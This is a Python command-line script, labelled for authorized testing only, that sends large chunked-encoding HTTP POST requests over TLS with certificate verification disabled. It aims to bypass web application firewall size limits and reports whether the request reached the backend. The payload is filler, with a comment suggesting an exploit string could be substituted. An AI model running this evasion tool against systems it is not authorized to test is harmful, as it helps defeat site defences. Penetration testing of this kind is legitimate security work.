#!/usr/bin/env python3
"""
HTTP Chunked Transfer-Encoding Bypass Tester
---------------------------------------------
Purpose: Complete a valid TLS handshake, then send a large HTTP POST
         request using Transfer-Encoding: chunked to bypass WAF size limits.
Authorized testing only!
"""

import socket
import ssl
import time
import argparse
import sys

def test_chunked_bypass(target, port, host, path, payload_size, chunk_size, delay):
    print(f"[*] Target: {target}:{port}")
    print(f"[*] SNI/Host: {host}")
    print(f"[*] Path: {path}")
    print(f"[*] Total Payload: {payload_size} bytes")
    print(f"[*] Chunk Size: {chunk_size} bytes\n")

    # 1. Setup Context to ignore SSL errors (since we're testing)
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE

    # 2. TCP Connection
    try:
        sock = socket.create_connection((target, port), timeout=5.0)
        print("[+] TCP 3-way handshake completed")
    except Exception as e:
        print(f"[!] TCP Connect failed: {e}")
        return

    # 3. TLS Handshake (This will send a valid ClientHello with our SNI)
    try:
        ssock = context.wrap_socket(sock, server_hostname=host)
        print(f"[+] TLS Handshake completed (Version: {ssock.version()})")
    except Exception as e:
        print(f"[!] TLS Handshake failed: {e}")
        sock.close()
        return

    # 4. Prepare HTTP Headers
    # We use chunked encoding so we don't send a Content-Length header
    headers = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: Mozilla/5.0\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: close\r\n\r\n"
    )

    try:
        print("[*] Sending HTTP Headers...")
        ssock.sendall(headers.encode())

        print(f"[*] Sending payload in chunks of {chunk_size} bytes...")
        # Generate payload (e.g., repeating 'A's or a specific exploit string)
        payload = b"A" * payload_size
        
        sent_bytes = 0
        for i in range(0, len(payload), chunk_size):
            chunk = payload[i:i+chunk_size]
            # Format chunk: <hex length>\r\n<data>\r\n
            hex_len = f"{len(chunk):x}"
            chunk_data = f"{hex_len}\r\n".encode() + chunk + b"\r\n"
            
            ssock.sendall(chunk_data)
            sent_bytes += len(chunk)
            print(f"    -> Sent chunk: {sent_bytes}/{payload_size} bytes")
            
            if delay > 0:
                time.sleep(delay)

        # Send terminating chunk (0\r\n\r\n)
        ssock.sendall(b"0\r\n\r\n")
        print("[+] Finished sending chunked payload")

        # 5. Receive Response
        print("\n[*] Waiting for HTTP Response...")
        ssock.settimeout(5.0)
        response = b""
        try:
            while True:
                data = ssock.recv(4096)
                if not data:
                    break
                response += data
        except socket.timeout:
            pass

        if not response:
            print("[!] Result: NO_RESPONSE / CONN_CLOSED (WAF dropped)")
        else:
            status_line = response.split(b"\r\n")[0].decode('utf-8', errors='ignore')
            print(f"[+] HTTP Response: {status_line}")
            
            # Check for block indicators
            if "403" in status_line or "406" in status_line or "413" in status_line:
                print("    [!] WAF/Server BLOCKED the request")
            elif "200" in status_line or "400" in status_line or "500" in status_line:
                print("    [+] Request REACHED the backend server! Bypass Worked!")
            elif "502" in status_line or "503" in status_line:
                print("    [!] Backend Error (Server might have rejected it)")

    except ConnectionResetError:
        print("\n[!] Result: TCP_RST (WAF actively blocked the connection)")
    except Exception as e:
        print(f"\n[!] Error during HTTP transfer: {e}")
    finally:
        ssock.close()

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", required=True, help="Target IP")
    ap.add_argument("-p", "--port", type=int, default=443)
    ap.add_argument("-H", "--host", default="example.com", help="SNI and Host header")
    ap.add_argument("-u", "--path", default="/", help="URL path")
    ap.add_argument("-s", "--size", type=int, default=20000, help="Total payload size (e.g. 20KB)")
    ap.add_argument("-c", "--chunk", type=int, default=1000, help="Chunk size")
    ap.add_argument("-d", "--delay", type=float, default=0.05, help="Delay between chunks")
    
    args = ap.parse_args()
    test_chunked_bypass(args.target, args.port, args.host, args.path, args.size, args.chunk, args.delay)
